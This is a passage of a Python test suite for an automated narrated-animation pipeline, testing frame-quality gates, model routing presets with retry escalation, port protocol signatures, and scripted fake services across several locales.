            frame_hash="h1",
            active_pixel_ratio=0.40,
        ),
    ]
    ok_report = evaluate_gate_a(
        clean_frames,
        scene_duration_seconds=5.0,
        alignment_duration_seconds=4.8,
    )
    assert isinstance(ok_report, GateAReport)
    assert ok_report.passed is True
    assert ok_report.violations == ()

    # Empty frames fail closed without raising.
    empty_report = evaluate_gate_a([], scene_duration_seconds=5.0, alignment_duration_seconds=5.0)
    assert empty_report.passed is False
    assert empty_report.checked_frames == 0

    # Detect clipping, blank, out-of-order frozen streak, IoU overlap, and duration drift.
    defective_frames = [
        FrameTelemetry(
            frame_index=2,
            timestamp_seconds=5.0,
            boxes=(
                BoundingBox(x_min=0.2, y_min=0.2, x_max=0.6, y_max=0.6),
                BoundingBox(x_min=0.25, y_min=0.25, x_max=0.65, y_max=0.65),
            ),
            frame_hash="same",
            active_pixel_ratio=0.2,
        ),
        FrameTelemetry(
            frame_index=1,
            timestamp_seconds=2.5,
            boxes=(BoundingBox(x_min=0.01, y_min=0.1, x_max=0.5, y_max=0.5),),
            frame_hash="same",
            active_pixel_ratio=0.0005,
        ),
    ]
    bad_report = evaluate_gate_a(
        defective_frames,
        scene_duration_seconds=6.0,
        alignment_duration_seconds=5.0,
    )
    assert bad_report.passed is False
    assert bad_report.clipped_frames == (1,)
    assert bad_report.blank_frames == (1,)
    assert bad_report.frozen_frames == (2,)
    assert bad_report.overlapping_frames == (2,)
    assert bad_report.max_observed_iou > 0.15
    assert bad_report.duration_drift_seconds == 1.0
    joined_violations = "\n".join(bad_report.violations)
    assert "scene=6.00s is too long vs audio=5.00s" in joined_violations
    assert "avoid long self.wait pauses" in joined_violations
    assert (
        joined_violations.endswith(f"({defective_frames[0].frame_index}).")
        or "frames: [2]." in joined_violations
    )

    # Verify named box labels appear in clipping and overlap violations when provided.
    labeled_frames = [
        FrameTelemetry(
            frame_index=0,
            timestamp_seconds=0.0,
            boxes=(
                BoundingBox(x_min=0.01, y_min=0.2, x_max=0.4, y_max=0.5, label="text:Ghost"),
                BoundingBox(
                    x_min=0.1, y_min=0.2, x_max=0.42, y_max=0.5, label="card:Virtual Clock"
                ),
            ),
            frame_hash="lb0",
            active_pixel_ratio=0.3,
        )
    ]
    labeled_rep = evaluate_gate_a(
        labeled_frames, scene_duration_seconds=5.0, alignment_duration_seconds=5.0
    )
    labeled_msg = "\n".join(labeled_rep.violations)
    assert "frame 0:text:Ghost" in labeled_msg
    assert "frame 0: text:Ghost vs card:Virtual Clock IoU=" in labeled_msg

    # Wide code_card burying small text fails containment even when IoU <= 0.15.
    burial_rep = evaluate_gate_a(
        [
            FrameTelemetry(
                frame_index=0,
                timestamp_seconds=0.0,
                boxes=(
                    BoundingBox(x_min=0.08, y_min=0.40, x_max=0.92, y_max=0.58, label="code_card"),
                    BoundingBox(
                        x_min=0.42, y_min=0.46, x_max=0.58, y_max=0.51, label="text:Bug Detection"
                    ),
                ),
                frame_hash="b0",
                active_pixel_ratio=0.3,
            )
        ],
        scene_duration_seconds=5.0,
        alignment_duration_seconds=5.0,
    )
    assert burial_rep.passed is False and burial_rep.overlapping_frames == (0,)
    assert "code_card vs text:Bug Detection" in "\n".join(burial_rep.violations)
    assert "(cover=1.00)" in "\n".join(burial_rep.violations)

    # Bare unfilled Circle enclosing small text is allowed without false-positive overlap.
    circle_rep = evaluate_gate_a(
        [
            FrameTelemetry(
                frame_index=0,
                timestamp_seconds=0.0,
                boxes=(
                    BoundingBox(x_min=0.30, y_min=0.25, x_max=0.70, y_max=0.75, label="Circle"),
                    BoundingBox(x_min=0.47, y_min=0.47, x_max=0.53, y_max=0.53, label="text:12"),
                ),
                frame_hash="c0",
                active_pixel_ratio=0.2,
            )
        ],
        scene_duration_seconds=5.0,
        alignment_duration_seconds=5.0,
    )
    assert circle_rep.passed is True

    # Mobject-only diagnostic frames preserve prev_hash freeze detection across pixel frames.
    freeze_rep = evaluate_gate_a(
        [
            FrameTelemetry(
                frame_index=0,
                timestamp_seconds=1.0,
                boxes=(BoundingBox(x_min=0.1, y_min=0.1, x_max=0.4, y_max=0.4, label="card:A"),),
                frame_hash="dup",
                active_pixel_ratio=0.2,
            ),
            FrameTelemetry(
                frame_index=2,
                timestamp_seconds=3.0,
                boxes=(BoundingBox(x_min=0.1, y_min=0.1, x_max=0.4, y_max=0.4, label="card:B"),),
                frame_hash=None,
                active_pixel_ratio=None,
            ),
            FrameTelemetry(
                frame_index=1,
                timestamp_seconds=4.0,
                boxes=(BoundingBox(x_min=0.1, y_min=0.1, x_max=0.4, y_max=0.4, label="card:C"),),
                frame_hash="dup",
                active_pixel_ratio=0.2,
            ),
        ],
        scene_duration_seconds=5.0,
        alignment_duration_seconds=5.0,
    )
    assert freeze_rep.frozen_frames == (1,)

    # Invalid kwargs raise PixelQaError; invalid BoundingBox or verdict raises ValidationError.
    with pytest.raises(PixelQaError):
        evaluate_gate_a(clean_frames, scene_duration_seconds=0.0, alignment_duration_seconds=1.0)
    with pytest.raises(PixelQaError):
        evaluate_gate_a(
            clean_frames,
            scene_duration_seconds=1.0,
            alignment_duration_seconds=1.0,
            safe_margin=0.5,
        )
    with pytest.raises(PixelQaError):
        evaluate_gate_a(
            clean_frames,
            scene_duration_seconds=True,
            alignment_duration_seconds=1.0,
        )
    with pytest.raises(ValidationError):
        BoundingBox(x_min=0.5, y_min=0.1, x_max=0.5, y_max=0.9)
    with pytest.raises(ValidationError):
        VisualCritiqueVerdict.model_validate(
            {"verdict": "APPROVE", "issues": (), "suggested_fixes": (), "confidence": 1.1},
        )
    with pytest.raises(ValidationError):
        VisualCritiqueVerdict.model_validate(
            {
                "verdict": "APPROVE",
                "issues": (),
                "suggested_fixes": (),
                "confidence": float("nan"),
            },
        )
    with pytest.raises(ValidationError):
        VisualCritiqueVerdict.model_validate(
            {
                "verdict": "APPROVE",
                "issues": (),
                "suggested_fixes": (),
                "confidence": 0.9,
                "extra": "nope",
            },
        )


# P2-EC-13: Tiered model routing presets, Attempt-3 escalation, and cross-family Gate B.
def test_p2_ec13_model_routing_profiles_and_attempt3_escalation() -> None:
    """Verify all 6 routing presets, Attempt-3 escalation, and strict validation (`P2-EC-13`)."""
    cloud = get_model_routing_profile("cloud_gemini_v1")
    local = get_model_routing_profile("local_ollama_gpu_v1")
    hybrid = get_model_routing_profile("hybrid_ultra_v1")
    a100 = get_model_routing_profile("local_a100_v2")
    l4 = get_model_routing_profile("local_l4_v2")
    t4 = get_model_routing_profile("local_t4_v2")

    # Every built-in profile must map all 10 NodeRole entries.
    for profile in (cloud, local, hybrid, a100, l4, t4):
        assert set(profile.routes) == set(NodeRole)

    # All v1 presets preserve default temperature=0.1 for backward compatibility.
    for v1_profile in (cloud, local, hybrid):
        assert all(ep.temperature == 0.1 for ep in v1_profile.routes.values())

    # Verify cloud_gemini_v1 tiered assignments.
    assert cloud.resolve(NodeRole.DETERMINISTIC_GATES).tier == ModelTier.ZERO_LLM
    assert cloud.resolve(NodeRole.STAGE1_BATCH_TRIAGE).model_name == "gemini-3.5-flash-lite"
    assert cloud.resolve(NodeRole.SCENE_CODER_INITIAL).model_name == "gemini-3.8-flash"
    assert cloud.resolve(NodeRole.TTS_NARRATOR_DRAFT).model_name == "gemini-3.8-flash-lite-tts"
    assert cloud.resolve(NodeRole.TTS_NARRATOR_FINAL).model_name == "gemini-3.8-flash-tts"

    # Verify local_ollama_gpu_v1 is 100% zero_cost_local with loopback Ollama & Piper.
    assert all(ep.zero_cost_local for ep in local.routes.values())
    assert local.resolve(NodeRole.METADATA_PACKAGING).model_name == "gemma4"
    assert local.resolve(NodeRole.SCENE_CODER_INITIAL).model_name == "gemma4:26b"
    assert local.resolve(NodeRole.VISION_CRITIC_GATE_B).model_name == "gemma4:31b"
    assert local.resolve(NodeRole.TTS_NARRATOR_FINAL).provider == "piper"

    # Verify v2 Colab GPU profiles: zero-cost, 180s Ollama timeout, and role temperatures.
    det_roles = (
        NodeRole.STAGE1_BATCH_TRIAGE,
        NodeRole.METADATA_PACKAGING,
        NodeRole.VISION_CRITIC_GATE_B,
    )
    gen_roles = (
        NodeRole.BLUEPRINT_ARCHITECT,
        NodeRole.LOCALE_TRANSLATOR,
        NodeRole.SCENE_CODER_INITIAL,
        NodeRole.SCENE_CODER_ESCALATION,
    )
    for v2_profile in (a100, l4, t4):
        assert all(ep.zero_cost_local for ep in v2_profile.routes.values())
        ollama_eps = [ep for ep in v2_profile.routes.values() if ep.provider == "ollama"]
        assert all(ep.timeout_seconds >= 180.0 for ep in ollama_eps)
        assert all(v2_profile.resolve(r).temperature == 0.0 for r in det_roles)
        assert all(v2_profile.resolve(r).temperature == 0.2 for r in gen_roles)
        assert v2_profile.resolve(NodeRole.TTS_NARRATOR_DRAFT).provider == "piper"
        final_ep = v2_profile.resolve(NodeRole.TTS_NARRATOR_FINAL)
        assert final_ep.provider == "chatterbox"
        assert final_ep.model_name == "chatterbox-french-v1"
        assert final_ep.zero_cost_local is True

    # Verify exact v2 model assignments, tiers, and Attempt-3 escalation tags.
    assert a100.resolve(NodeRole.STAGE1_BATCH_TRIAGE).model_name == "qwen3.8:27b"
    assert a100.resolve(NodeRole.STAGE1_BATCH_TRIAGE).tier == ModelTier.HEAVY_REASONING_VISION
    assert a100.resolve(NodeRole.BLUEPRINT_ARCHITECT).model_name == "qwen3.8:27b"
    assert a100.resolve(NodeRole.LOCALE_TRANSLATOR).model_name == "gemma4:31b"
    assert a100.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=1).model_name == "qwen3-coder:30b"
    assert a100.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=3).model_name == "gemma4:31b"
    assert a100.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=3).temperature == 0.2
    assert a100.resolve(NodeRole.VISION_CRITIC_GATE_B).model_name == "gemma4:31b"

    assert l4.resolve(NodeRole.STAGE1_BATCH_TRIAGE).model_name == "gemma4:26b"
    assert l4.resolve(NodeRole.STAGE1_BATCH_TRIAGE).tier == ModelTier.FRONTIER_FLASH
    assert l4.resolve(NodeRole.BLUEPRINT_ARCHITECT).model_name == "gemma4:26b"
    assert l4.resolve(NodeRole.LOCALE_TRANSLATOR).model_name == "gemma4:26b"
    assert l4.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=1).model_name == "qwen3-coder:30b"
    assert l4.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=3).model_name == "gemma4:26b"
    assert l4.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=3).temperature == 0.2
    assert l4.resolve(NodeRole.VISION_CRITIC_GATE_B).model_name == "qwen3-vl:8b-instruct"

    assert t4.resolve(NodeRole.STAGE1_BATCH_TRIAGE).model_name == "gemma4:12b"
    assert t4.resolve(NodeRole.STAGE1_BATCH_TRIAGE).tier == ModelTier.LITE_FAST
    assert t4.resolve(NodeRole.BLUEPRINT_ARCHITECT).tier == ModelTier.FRONTIER_FLASH
    assert t4.resolve(NodeRole.LOCALE_TRANSLATOR).model_name == "gemma4:12b"
    assert t4.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=1).model_name == "gemma4:12b"
    assert t4.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=1).timeout_seconds == 180.0
    t4_a3 = t4.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=3)
    assert t4_a3.model_name == "gemma4:12b"
    assert t4_a3.tier == ModelTier.HEAVY_REASONING_VISION
    assert t4_a3.timeout_seconds == 240.0
    assert t4.resolve(NodeRole.VISION_CRITIC_GATE_B).model_name == "qwen3-vl:8b-instruct"

    # Verify list_profile_ollama_models returns deterministic deduplicated pipeline order.
    assert list_profile_ollama_models("cloud_gemini_v1") == ()
    assert list_profile_ollama_models("local_ollama_gpu_v1") == (
        "gemma4",
        "gemma4:31b",
        "gemma4:26b",
    )
    assert list_profile_ollama_models("hybrid_ultra_v1") == ("gemma4:26b", "gemma4")
    assert list_profile_ollama_models("local_a100_v2") == (
        "qwen3.8:27b",
        "gemma4:31b",
        "qwen3-coder:30b",
    )
    assert list_profile_ollama_models("local_l4_v2") == (
        "gemma4:26b",
        "qwen3-coder:30b",
        "qwen3-vl:8b-instruct",
    )
    assert list_profile_ollama_models("local_t4_v2") == ("gemma4:12b", "qwen3-vl:8b-instruct")
    with pytest.raises(ModelRoutingError):
        list_profile_ollama_models("unknown_profile")

    # Verify hybrid_ultra_v1 Attempt-3 escalation and cross-family Gate B isolation.
    coder_a1 = hybrid.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=1)
    coder_a2 = hybrid.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=2)
    coder_a3 = hybrid.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=3)
    coder_a4 = hybrid.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=4)
    critic = hybrid.resolve(NodeRole.VISION_CRITIC_GATE_B)

    assert coder_a1.provider == "ollama"
    assert coder_a1.model_name == "gemma4:26b"
    assert coder_a1.zero_cost_local is True
    assert coder_a2 == coder_a1
    assert coder_a3.provider == "gemini"
    assert coder_a3.model_name == "gemini-3.8-flash"
    assert coder_a3.zero_cost_local is False
    assert coder_a4 == coder_a3
    assert critic.provider == "gemini"
    assert critic.zero_cost_local is False

    # Verify overrides and defensive copy of routes dictionary.
    custom_ep = ModelEndpointSpec(
        provider="agy_sdk",
        model_name="custom-coder",
        tier=ModelTier.FRONTIER_FLASH,
        zero_cost_local=False,
    )
    overridden = get_model_routing_profile(
        "hybrid_ultra_v1",
        overrides={NodeRole.SCENE_CODER_INITIAL: custom_ep},
    )
    assert overridden.resolve(NodeRole.SCENE_CODER_INITIAL).model_name == "custom-coder"

    # Verify ModelRoutingError and strict Pydantic extra="forbid" / StrictFloat rejections.
    with pytest.raises(ModelRoutingError):
        get_model_routing_profile("unknown_profile")
    with pytest.raises(ModelRoutingError):
        hybrid.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=0)
    with pytest.raises(ModelRoutingError):
        hybrid.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=True)
    with pytest.raises(ModelRoutingError):
        ModelRoutingProfile(
            profile_id="partial",
            routes={NodeRole.DETERMINISTIC_GATES: cloud.resolve(NodeRole.DETERMINISTIC_GATES)},
        ).resolve(NodeRole.SCENE_CODER_INITIAL)
    with pytest.raises(ValidationError):
        ModelEndpointSpec.model_validate(
            {
                "provider": "gemini",
                "model_name": "gemini-3.8-flash",
                "tier": ModelTier.FRONTIER_FLASH,
                "zero_cost_local": False,
                "temperature": float("nan"),
            },
        )
    with pytest.raises(ValidationError):
        ModelEndpointSpec.model_validate(
            {
                "provider": "gemini",
                "model_name": "gemini-3.8-flash",
                "tier": ModelTier.FRONTIER_FLASH,
                "zero_cost_local": False,
                "timeout_seconds": "120.0",
            },
        )
    with pytest.raises(ValidationError):
        ModelEndpointSpec.model_validate(
            {
                "provider": "gemini",
                "model_name": "gemini-3.8-flash",
                "tier": ModelTier.FRONTIER_FLASH,
                "zero_cost_local": False,
                "timeout_seconds": True,
            },
        )
    with pytest.raises(ValidationError):
        ModelEndpointSpec.model_validate(
            {
                "provider": "gemini",
                "model_name": "gemini-3.8-flash",
                "tier": ModelTier.FRONTIER_FLASH,
                "zero_cost_local": False,
                "timeout_seconds": float("inf"),
            },
        )
    with pytest.raises(ValidationError):
        ModelEndpointSpec.model_validate(
            {
                "provider": "gemini",
                "model_name": "gemini-3.8-flash",
                "tier": ModelTier.FRONTIER_FLASH,
                "zero_cost_local": False,
                "extra_key": "forbidden",
            },
        )


# Protocol & Zero-History Gate B tests covering all 6 studio_port protocols and DTOs.
def test_ports_protocol_compliance_and_zero_history_critic() -> None:
    """Verify 6 Protocol compliances, DTO checks, and 4-arg Zero-History critic signature."""
    pairs: list[tuple[object, type[Any]]] = [
        (FakeScriptSynthesisPort(), ScriptSynthesisPort),
        (FakeTtsPort(), TtsPort),
        (FakeAudioTranscriptionPort(), AudioTranscriptionPort),
        (FakeSceneCoderPort(), SceneCoderPort),
        (FakeRendererPort(), RendererPort),
        (FakeVisionCriticPort(), VisionCriticPort),
    ]
    # Check every runtime-checkable protocol against both its fake and a plain object.
    for fake, proto in pairs:
        assert isinstance(fake, proto)
        assert not isinstance(object(), proto)

    # Confirm every port and fake method is an async coroutine function.
    for target in (ScriptSynthesisPort, FakeScriptSynthesisPort):
        assert inspect.iscoroutinefunction(target.synthesize_blueprint)
        assert inspect.iscoroutinefunction(target.localize_script)
    for fake_cls, proto_cls, method_name in (
        (FakeTtsPort, TtsPort, "synthesize_narration"),
        (FakeAudioTranscriptionPort, AudioTranscriptionPort, "transcribe_audio"),
        (FakeSceneCoderPort, SceneCoderPort, "generate_scene_code"),
        (FakeRendererPort, RendererPort, "render_scene"),
        (FakeVisionCriticPort, VisionCriticPort, "critique_contact_sheet"),
    ):
        assert inspect.iscoroutinefunction(getattr(proto_cls, method_name))
        assert inspect.iscoroutinefunction(getattr(fake_cls, method_name))

    # Enforce strict 4-argument Zero-History signature on VisionCriticPort & FakeVisionCriticPort.
    proto_sig = inspect.signature(VisionCriticPort.critique_contact_sheet)
    assert list(proto_sig.parameters) == [
        "self",
        "contact_sheet_path",
        "blueprint",
        "font_profile",
        "endpoint",
    ]
    # Ensure no variadic *args or **kwargs backdoor can bypass Zero-History isolation.
    for param in proto_sig.parameters.values():
        assert param.kind not in (
            inspect.Parameter.VAR_POSITIONAL,
            inspect.Parameter.VAR_KEYWORD,
        )
    # Resolve stringized annotations to verify exact parameter and return types.
    hints = typing.get_type_hints(VisionCriticPort.critique_contact_sheet)
    assert hints == {
        "contact_sheet_path": str,
        "blueprint": SceneBlueprint,
        "font_profile": LocaleFontProfile,
        "endpoint": ModelEndpointSpec,
        "return": VisualCritiqueVerdict,
    }
    # Verify bound fake method and VisionCriticCall expose the exact same 4 fields.
    fake_sig = inspect.signature(FakeVisionCriticPort().critique_contact_sheet)
    assert list(fake_sig.parameters) == [
        "contact_sheet_path",
        "blueprint",
        "font_profile",
        "endpoint",
    ]
    assert [f.name for f in dataclasses.fields(VisionCriticCall)] == [
        "contact_sheet_path",
        "blueprint",
        "font_profile",
        "endpoint",
    ]

    # Validate transport DTO invariants across TTS, ASR, and Render results.
    track = AlignmentTrack(locale="fr-FR", words=(), total_duration_seconds=1.0)
    with pytest.raises(ValueError, match="audio_path"):
        TtsSynthesisResult(audio_path="   ", alignment=track)
    # AudioTranscriptionResult canonicalizes locale casing while allowing empty transcripts.
    asr_dto = AudioTranscriptionResult(locale="fr-fr", transcript="", alignment=track)
    assert asr_dto.locale == "fr-FR"
    with pytest.raises(LocaleError):
        AudioTranscriptionResult(locale="bad_locale", transcript="", alignment=track)
    artifact = SceneArtifact(
        scene_id="s1",
        locale="fr-FR",
        visual_style=VisualStyle.MANIM_TECHNICAL,
        source_code="x = 1\n",
    )
    # RenderResult must reject bools, non-positive durations, and non-finite floats.
    for bad_dur in (True, 0.0, -1.0, math.nan, math.inf):
        with pytest.raises(ValueError, match="scene_duration_seconds"):
            RenderResult(artifact=artifact, frame_telemetry=(), scene_duration_seconds=bad_dur)


# Stateful call-log, scripted failure/retry queues, and end-to-end fake pipeline tests.
def test_fakes_stateful_call_logs_and_scripted_retries() -> None:
    """Verify stateful call logs and FIFO failure/retry queues across all 6 fakes."""
    brief = _make_sample_brief()
    profile = get_model_routing_profile("hybrid_ultra_v1")
    fr_font = resolve_locale_font_profile("fr-FR")

    async def _exercise_all_fakes() -> None:
        """Drive all 6 Studio fakes asynchronously via `asyncio.run(...)`."""
        custom_bp = _make_blueprint(style=VisualStyle.MANIM_TECHNICAL)
        script_port = FakeScriptSynthesisPort(
            blueprint_outcomes=[StudioError("transient bp error"), custom_bp],
            locale_pack_outcomes=[StudioError("rate limit")],
        )
        # Attempt 1 raises scripted error while still logging ScriptSynthesisCall.
        with pytest.raises(StudioError, match="transient bp error"):
            await script_port.synthesize_blueprint(
                brief,
                VisualStyle.MANIM_TECHNICAL,
                AspectProfile.LANDSCAPE_16X9,
                profile.resolve(NodeRole.BLUEPRINT_ARCHITECT),
            )
        # Attempt 2 consumes the custom blueprint queued after the failure.
        bp = await script_port.synthesize_blueprint(
            brief,
            VisualStyle.MANIM_TECHNICAL,
            AspectProfile.LANDSCAPE_16X9,
            profile.resolve(NodeRole.BLUEPRINT_ARCHITECT),
        )
        assert bp == custom_bp
        # Attempt 1 localization raises scripted rate-limit error.
        with pytest.raises(StudioError, match="rate limit"):
            await script_port.localize_script(
                brief,
                bp,
                fr_font,
                profile.resolve(NodeRole.LOCALE_TRANSLATOR),
            )
        # Attempt 2 falls back to deterministic policy-aligned pack construction.
        pack = await script_port.localize_script(
            brief,
            bp,
            fr_font,
            profile.resolve(NodeRole.LOCALE_TRANSLATOR),
        )
        # Confirm both unified calls and split blueprint/locale queues recorded telemetry.
        assert script_port.call_count == 4
        assert len(script_port.blueprint_calls) == 2
        assert len(script_port.locale_pack_calls) == 2
        assert isinstance(script_port.calls[0], ScriptSynthesisCall)
        assert script_port.calls[0].visual_style == VisualStyle.MANIM_TECHNICAL
        assert script_port.calls[0].aspect_profile == AspectProfile.LANDSCAPE_16X9
        assert script_port.locale_pack_calls[0].blueprint_scene_id == bp.scene_id

        # FakeTtsPort: fail-closed blank output_dir + scripted retry + TtsCall fields.
        tts_port = FakeTtsPort(outcomes=[AudioQaError("tts backend timeout")])
        with pytest.raises(AudioQaError):
            await tts_port.synthesize_narration(
                pack,
                profile.resolve(NodeRole.TTS_NARRATOR_DRAFT),
                output_dir="   ",
            )
        with pytest.raises(AudioQaError, match="tts backend timeout"):
            await tts_port.synthesize_narration(
                pack,
                profile.resolve(NodeRole.TTS_NARRATOR_DRAFT),
                output_dir="out/fr-FR/",
            )
        tts_res = await tts_port.synthesize_narration(
            pack,
            profile.resolve(NodeRole.TTS_NARRATOR_FINAL),
            output_dir="out/fr-FR/",
        )
        assert tts_port.call_count == 3
        assert isinstance(tts_port.calls[2], TtsCall)
        assert tts_port.calls[2].brief_id == pack.brief_id
        assert tts_port.calls[2].phonetic_terms == ()
        assert tts_res.audio_path == "out/fr-FR/brief-kv-01.wav"

        # FakeAudioTranscriptionPort: preconditions + scripted retry + default fallback.
        asr_port = FakeAudioTranscriptionPort(outcomes=[AudioQaError("whisper busy")])
        with pytest.raises(AudioQaError):
            await asr_port.transcribe_audio("   ", "fr-FR")
        with pytest.raises(LocaleError):
            await asr_port.transcribe_audio(tts_res.audio_path, "invalid_loc")
        with pytest.raises(AudioQaError, match="whisper busy"):
            await asr_port.transcribe_audio(tts_res.audio_path, "fr-fr")
        asr_res = await asr_port.transcribe_audio(tts_res.audio_path, "fr-fr")
        assert asr_port.call_count == 4
        assert isinstance(asr_port.calls[0], AudioTranscriptionCall)
        assert asr_res.transcript == "bonjour monde"

        # FakeSceneCoderPort: locale mismatch guard + Attempt-1..3 escalation.
        coder_port = FakeSceneCoderPort(
            outcomes=["eval('bad')", StaticGuardError("lint reject")],
        )
        mismatch_align = AlignmentTrack(locale="en-US", words=(), total_duration_seconds=1.0)
        with pytest.raises(StudioError, match="Locale mismatch"):
            await coder_port.generate_scene_code(
                bp,
                pack,
                mismatch_align,
                profile.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=1),
            )
        # Attempt 1 returns invalid source; static guard catches it and feeds Attempt 2.
        bad_src = await coder_port.generate_scene_code(
            bp,
            pack,
            tts_res.alignment,
            profile.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=1),
        )
        with pytest.raises(StaticGuardError):
            validate_scene_source(bad_src, bp.visual_style)
        # Attempt 2 still uses initial endpoint and raises scripted StaticGuardError.
        with pytest.raises(StaticGuardError, match="lint reject"):
            await coder_port.generate_scene_code(
                bp,
                pack,
                tts_res.alignment,
                profile.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=2),
                prior_source=bad_src,
                repair_feedback=("StaticGuardError",),
            )
        # Attempt 3 escalates to SCENE_CODER_ESCALATION (gemini) and yields valid Manim code.
        good_src = await coder_port.generate_scene_code(
            bp,
            pack,
            tts_res.alignment,
            profile.resolve(NodeRole.SCENE_CODER_INITIAL, attempt=3),
            prior_source=bad_src,
            repair_feedback=("StaticGuardError",),
        )
        validate_scene_source(good_src, bp.visual_style)
        # Confirm SceneCoderCall captured the escalated endpoint and repair feedback.
        assert coder_port.call_count == 4
        assert isinstance(coder_port.calls[3], SceneCoderCall)
        assert coder_port.calls[3].endpoint.provider == "gemini"
        assert coder_port.calls[3].repair_feedback == ("StaticGuardError",)

        # FakeRendererPort: blank guards + scripted crash + Gate-A-passing default.
        renderer_port = FakeRendererPort(outcomes=[RenderError("headless crash")])
        with pytest.raises(RenderError):
            await renderer_port.render_scene(" ", bp, pack, tts_res.alignment, tts_res.audio_path)
        with pytest.raises(RenderError):
            await renderer_port.render_scene(good_src, bp, pack, tts_res.alignment, " ")
        with pytest.raises(RenderError):
            await renderer_port.render_scene(
                good_src,
                bp,
                pack,
                tts_res.alignment,
                tts_res.audio_path,
                output_dir="   ",
            )
        with pytest.raises(RenderError, match="headless crash"):
            await renderer_port.render_scene(
                good_src,
                bp,
                pack,
                tts_res.alignment,
                tts_res.audio_path,
            )
        render_res = await renderer_port.render_scene(
            good_src,
            bp,
            pack,
            tts_res.alignment,
            tts_res.audio_path,
            output_dir="renders/out/",
        )
        # Verify rendered default telemetry passes deterministic Gate A evaluation.
        assert renderer_port.call_count == 5
        assert isinstance(renderer_port.calls[4], RendererCall)
        gate_a = evaluate_gate_a(
            render_res.frame_telemetry,
            scene_duration_seconds=render_res.scene_duration_seconds,
            alignment_duration_seconds=tts_res.alignment.total_duration_seconds,
        )
        assert gate_a.passed is True

        # FakeVisionCriticPort: blank contact_sheet guard + REVISE -> APPROVE sequence.
        revise = VisualCritiqueVerdict(
            verdict="REVISE",
            issues=("Caption overlaps chart",),
            suggested_fixes=("Shift caption downward",),
            confidence=0.84,
        )
        critic_port = FakeVisionCriticPort(outcomes=[revise])
        with pytest.raises(PixelQaError):
            await critic_port.critique_contact_sheet(
                " ",
                bp,
                fr_font,
                profile.resolve(NodeRole.VISION_CRITIC_GATE_B),
            )
        # First valid critique returns scripted REVISE verdict.
        verdict1 = await critic_port.critique_contact_sheet(
            render_res.artifact.contact_sheet_path or "sheet.png",
            bp,
            fr_font,
            profile.resolve(NodeRole.VISION_CRITIC_GATE_B),
        )
        # Second valid critique falls back to default APPROVE verdict.
        verdict2 = await critic_port.critique_contact_sheet(
            render_res.artifact.contact_sheet_path or "sheet.png",
            bp,
            fr_font,
            profile.resolve(NodeRole.VISION_CRITIC_GATE_B),
        )
        assert verdict1.verdict == "REVISE"
        assert verdict2.verdict == "APPROVE"
        assert critic_port.call_count == 3

    # Execute the full multi-port async flow inside `asyncio.run(...)`.
    asyncio.run(_exercise_all_fakes())


# Scripted FakeAudioTranscriptionPort pass-path and retry tests across Unicode scripts.
def test_fakes_scripted_audio_qa_pass_paths_and_retries() -> None:
    """Verify scripted `FakeAudioTranscriptionPort` AudioQA pass-paths and retry loops."""
    endpoint = get_model_routing_profile("hybrid_ultra_v1").resolve(NodeRole.TTS_NARRATOR_FINAL)

    async def _run_audio_qa_paths() -> None:
        """Exercise French, Arabic, and Ethiopic AudioQA pass-paths and retry recovery."""
        # 1. French diacritics fail-then-recover AudioQA retry path.
        fr_pack = _make_script_pack(
            "fr-FR",
            narration_beats={"beat-1": "Découvrons le KV-Cache et l'œuvre française."},
        )
        tts_port = FakeTtsPort()
        fr_tts = await tts_port.synthesize_narration(fr_pack, endpoint)
        bad_asr = AudioTranscriptionResult(
            locale="fr-FR",
            transcript="mots inconnus faux erronés aléatoires",
            alignment=fr_tts.alignment,
        )
        good_asr = AudioTranscriptionResult(
            locale="fr-FR",
            transcript="Découvrons le KV-Cache et l'œuvre française.",
            alignment=fr_tts.alignment,
        )
        asr_port = FakeAudioTranscriptionPort(outcomes=[bad_asr, good_asr])
        expected_fr = " ".join(fr_pack.narration_beats.values())

        # Attempt 1 produces hallucinated French tokens and fails AudioQA.
        first = await asr_port.transcribe_audio(fr_tts.audio_path, "fr-FR")
        assert score_transcript_alignment(expected_fr, first.transcript).passed is False
        # Attempt 2 returns matching NFC French transcript and passes AudioQA.
        second = await asr_port.transcribe_audio(fr_tts.audio_path, "fr-FR")
        metrics_fr = score_transcript_alignment(expected_fr, second.transcript)
        assert metrics_fr.passed is True
        assert metrics_fr.recall == 1.0
        assert asr_port.call_count == 2

        # 2. Arabic and Ethiopic scripted pass-paths.
        for loc, text in (
            ("ar-MA", "تخزين الشبكة العصبية المحلية"),
            ("am-ET", "የአማርኛ ቴክኒካል ማብራሪያ"),
        ):
            pack = _make_script_pack(loc, narration_beats={"beat-1": text})
            tts_res = await tts_port.synthesize_narration(pack, endpoint)
            scripted_asr = FakeAudioTranscriptionPort(
                outcomes=[
                    AudioTranscriptionResult(
                        locale=loc,
                        transcript=text,
                        alignment=tts_res.alignment,
                    )
                ]
            )
            # Confirm round-trip AudioQA passes without ASCII stripping on RTL/Ethiopic.
            asr_res = await scripted_asr.transcribe_audio(tts_res.audio_path, loc)
            metrics = score_transcript_alignment(text, asr_res.transcript)
            assert metrics.passed is True
            assert metrics.precision == 1.0

    # Drive async AudioQA pass/retry scenarios without `@pytest.mark.asyncio`.
    asyncio.run(_run_audio_qa_paths())


# Verify script-to-ASR projection, Gate A tpad/blank guards, and stage/i18n AST lint.
def test_pr22a_beat_sync_srt_gate_a_and_stage_lint() -> None:
    """Confirm PR #22A fixes Whisper homophones, blank tails, and stage/i18n lint traps."""
    from lucidia_manim_kit import srt_from_alignment
    from src.studio.audio_qa import project_script_alignment
    from src.studio.models import SceneBeatSpec, SceneBlueprint
    from src.studio.scene_linter import lint_scene_candidate

    # 1. Storyboard-order SRT projection fixes homophones & split compound tokens.
